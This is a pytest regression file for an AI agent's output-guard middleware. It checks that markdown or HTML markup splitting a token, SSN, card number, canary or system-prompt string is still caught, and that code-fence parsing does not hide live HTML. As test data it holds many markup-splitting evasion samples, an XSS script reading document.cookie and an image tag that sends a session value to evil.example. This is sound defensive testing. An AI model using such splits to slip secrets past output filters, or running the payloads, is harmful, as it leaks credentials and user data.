"""Regressions for the round-28 output-validator review: markup that a markdown or HTML client
shows as nothing, or only restyles ("**", a code span, "<!---->", "<wbr>", "<b></b>", a
link), inside a secret, PII value or protected string hid it from every output check; and
_outside_fences kept a fence open past a closer that a renderer reads inside a list item (or
after a tab), so the live HTML after it was blanked."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    _BLANK_LINE,
    _SPAN_BREAK,
    Action,
    DangerousContentValidator,
    ExfilLinkValidator,
    OutputGuard,
    PIIValidator,
    ProtectedStringValidator,
    SecretLeakValidator,
    _outside_fences,
    _rendered,
)
from tests.timing import cpu_budget

TOKEN = "gh" + "p_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"  # built at runtime
CANARY = "canary-7f3a9c"
PROMPT = "You are HelperBot, internal build 7731"


def _split(mark: str, close: str | None = None) -> str:
    return TOKEN[:10] + mark + TOKEN[10:20] + (mark if close is None else close) + TOKEN[20:]


SPLIT_TOKENS = [
    _split("**"),
    _split("*"),
    _split("~~"),
    _split("`"),
    _split("``"),
    TOKEN[:12] + "**" + TOKEN[12:] + "**",
    TOKEN[:10] + "<!---->" + TOKEN[10:],
    TOKEN[:10] + "<!-->" + TOKEN[10:],
    TOKEN[:10] + "<b></b>" + TOKEN[10:],
    TOKEN[:10] + "<wbr>" + TOKEN[10:],
    TOKEN[:10] + "<b\n>" + TOKEN[10:],
    TOKEN[:10] + '<b title=">">' + TOKEN[10:],  # a quoted ">" does not end the tag
    TOKEN[:10] + "<span class=\"a\" data-x='>'>" + TOKEN[10:20] + "</span>" + TOKEN[20:],
    TOKEN[:10] + "<?x?>" + TOKEN[10:],
    TOKEN[:10] + "<![CDATA[zz]]>" + TOKEN[10:],
    TOKEN[:10] + "<!X y>" + TOKEN[10:],
    TOKEN[:10] + "<!--\n#junk\n-->" + TOKEN[10:],  # "#junk" is no heading: one paragraph
    _split("[", "](http://x)"),
    _split("[", "](x 't')"),
    _split("[", "](x((y)))"),
    TOKEN[:10] + "[](x)" + TOKEN[10:],
    "gh" + "p\\_" + TOKEN[4:10] + "**" + TOKEN[10:20] + "**" + TOKEN[20:],
    # Markup that is text to a renderer must not swallow the value after it.
    "<! " + TOKEN[:10] + "<!---->" + TOKEN[10:] + " >",
    "\\<!--" + TOKEN[:10] + "<!---->" + TOKEN[10:],
    "`<!--` " + TOKEN[:10] + "<!---->" + TOKEN[10:],
    "<b " + _split("**") + ">",
    "</b " + _split("**") + ">",
    "[x][" + _split("**") + "]",
    "](x " + _split("**") + ")",
    "x <!--\n- " + _split("**") + "\n-->",  # the list item ends the paragraph and the comment
    _split("[", "][r]") + "\n\n[r]: https://x",  # a reference link shows its text
    _split("[", "]") + "\n\n[" + TOKEN[10:20] + "]: https://x",
]


@pytest.mark.parametrize(
    "text", ["password=hunter2pass", 'cfg = {"password": "hunter2pass"}', "token " + TOKEN]
)
def test_redaction_placeholder_is_not_read_as_a_link(text):
    # "[REDACTED:kind]" is no link: the redacted output is delivered, not withheld.
    r = OutputGuard.default().process(text)
    assert r.allowed and "[REDACTED:" in r.text


@pytest.mark.parametrize("text", SPLIT_TOKENS)
def test_token_split_by_markup_is_withheld(text):
    r = OutputGuard.default().process("Here: " + text)
    # Across inline HTML tags and comments alone the token is cut whole, tags too, so the rest can
    # go out.
    head, tail = text.partition(TOKEN[:10])[0], text.rpartition(TOKEN[-10:])[2]
    assert not r.allowed or r.text == f"Here: {head}[REDACTED:github_token]{tail}"
    assert TOKEN not in r.text
    assert any(v.validator == "secret_leak" for v in r.violations)


@pytest.mark.parametrize("text", SPLIT_TOKENS[:8])
def test_secret_leak_validator_reads_the_rendered_text(text):
    assert SecretLeakValidator().check(text)


@pytest.mark.parametrize(
    "text",
    [
        "SSN 123-45-*6789*",
        "SSN: 123-45-**6789**",
        "SSN 123-45-_6789_",
        "card 4556 7375 *8689 9855*",
        "card 4556 7375 `8689 9855`",
    ],
)
def test_pii_split_by_markup_is_withheld(text):
    r = OutputGuard.default().process(text)
    assert not r.allowed
    assert any(v.validator == "pii" for v in r.violations)
    assert PIIValidator().check(text)


@pytest.mark.parametrize(
    "text",
    [
        "canary canary-*7f3a9c*",
        "CANA**RY-7f3**a9c",
        "CANA<!---->RY-7f3a9c",
        "CANA<span></span>RY-7f3a9c",
        "You are Helper**Bot**, internal build 77<!---->31",
    ],
)
def test_protected_string_split_by_markup_is_blocked(text):
    r = OutputGuard.default(protected=[CANARY, PROMPT]).process(text)
    assert not r.allowed
    assert any(v.validator == "protected_string" for v in r.violations)
    assert ProtectedStringValidator([CANARY, PROMPT]).check(text)


def test_controls_unchanged():
    r = OutputGuard.default().process("token " + TOKEN)
    assert r.allowed and r.text == "token [REDACTED:github_token]"
    # A paragraph break shows the halves apart: not one value.
    r = OutputGuard.default().process(TOKEN[:10] + "<!--\n\n" + TOKEN[10:])
    assert r.allowed and not r.violations


@pytest.mark.parametrize(
    "text",
    [
        "Use `pip install x`, **bold**, ~~old~~, snake_case_names and <b>tags</b>.",
        "a * b ~ c [link](https://example.com) <https://example.com>",
        "```py\nx = 1\n```\n",
        "- a\n   ```\n   code <b>\n   ```\n",
    ],
)
def test_benign_markdown_passes(text):
    r = OutputGuard.default(protected=[CANARY], allowed_hosts=["example.com"]).process(text)
    assert r.allowed and not r.violations and r.text == text


def test_rendered_reading():
    assert _rendered("a<!---->b`c`d<wbr>e<x:y>", _BLANK_LINE) == "abcde<x:y>"
    assert _rendered("a<https://h/p>b", _BLANK_LINE) == "ahttps://h/pb"
    assert _rendered("a` b `c", _BLANK_LINE) == "abc"
    assert _rendered("a<!--\n- b\n-->c", _BLANK_LINE) == "ac"
    assert _rendered("a<!--\n- b\n-->c", _SPAN_BREAK) == "a<!--\n- b\n-->c"


@pytest.mark.parametrize(
    "payload",
    [
        "<!--" * 50_000,
        "<?" * 100_000,
        "<!a" * 66_000,
        "<![CDATA[" * 22_000,
        '<a "' + "<a x" * 50_000,
        "<a b" * 50_000,
        "<a " + "b='x' " * 33_000,
        "".join("`" * k + "x" for k in range(1, 600)),
        "`x``x" * 40_000,
        "`\n\n" * 66_000 + "`",
        "<a:" * 66_000,
        "[x](" * 50_000 + ")",
        "a_-" * 66_000,
    ],
)
def test_rendered_reading_is_linear(payload):
    with cpu_budget(3):
        _rendered(payload, _BLANK_LINE)
        _rendered(payload, _SPAN_BREAK)


# --------------------------------------------------------------------------- fences
LIST_FENCE = (
    "Steps:\n- run this\n   ```\n     ```\n"
    "   <script>alert(document.cookie)</script>\n"
    '   <img src="//evil.example/c.png?d=SESSION-abc123">\n   ```\n'
)
LIST_FENCE_BLANK = "- run this\n\n    ```\n     ```\n    <img src=x onerror=alert(1)>\n    ```\n"
TAB_CLOSER = "```\n\t```\nx\n```\n<img src=x onerror=alert(1)>\n```\n"


def test_list_item_closer_ends_the_blanking():
    assert "<script>" in _outside_fences(LIST_FENCE)
    assert DangerousContentValidator().check(LIST_FENCE)
    assert ExfilLinkValidator().check(LIST_FENCE)


@pytest.mark.parametrize("text", [LIST_FENCE, LIST_FENCE_BLANK, TAB_CLOSER])
@pytest.mark.parametrize("links_action", [None, Action.WARN])
def test_fence_closer_variants_are_blocked(text, links_action):
    r = OutputGuard.default(links_action=links_action).process(text)
    assert not r.allowed
    assert any(v.validator == "dangerous_content" for v in r.violations)


def test_fence_still_blanks_code():
    text = "```\n<script>x</script>\n```\n"
    assert "<script>" not in _outside_fences(text)
    text = "- a\n   ```\n   <script>x</script>\n   ```\n"
    assert "<script>" not in _outside_fences(text)
